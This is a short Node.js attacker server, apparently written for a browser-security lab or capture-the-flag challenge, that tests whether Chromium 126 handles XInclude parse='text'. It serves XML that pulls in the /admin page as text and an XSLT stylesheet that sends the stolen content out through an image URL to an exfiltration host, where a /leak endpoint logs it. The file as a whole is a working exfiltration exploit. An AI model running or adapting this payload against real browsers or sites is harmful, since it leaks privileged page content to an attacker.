// Test whether Chromium 126 processes XInclude parse="text" to read /admin raw text (bypassing XML well-formedness).
const http = require('http')
const EXFIL = process.env.EXFIL || 'host.docker.internal:4555'

// Source XML: XInclude /admin as TEXT, plus a stylesheet that exfils whatever text ended up in the tree.
const XML =
`<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="/view/expl/x.xsl"?>
<root xmlns:xi="http://www.w3.org/2001/XInclude">
<data><xi:include href="/admin" parse="text" encoding="utf-8"/></data>
</root>`

const XSL =
`<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="html"/>
<xsl:template match="/">
<html><body>
<xsl:variable name="t" select="string(/root/data)"/>
<p>len=<xsl:value-of select="string-length($t)"/></p>
<img>
  <xsl:attribute name="src">http://${EXFIL}/leak?len=<xsl:value-of select="string-length($t)"/>&amp;head=<xsl:value-of select="substring($t,1,120)"/></xsl:attribute>
</img>
</body></html>
</xsl:template>
</xsl:stylesheet>`

http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  if (u.pathname === '/leak') { console.log('[LEAK]', decodeURIComponent(u.search)); res.writeHead(200,{'content-type':'image/gif','content-length':'0'}); return res.end() }
  if (u.pathname === '/start') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XML) }
  if (u.pathname === '/x.xsl') { res.writeHead(200, { 'content-type': 'application/xml' }); return res.end(XSL) }
  res.writeHead(404); res.end()
}).listen(4555, () => console.log('xinclude_attacker on :4555'))
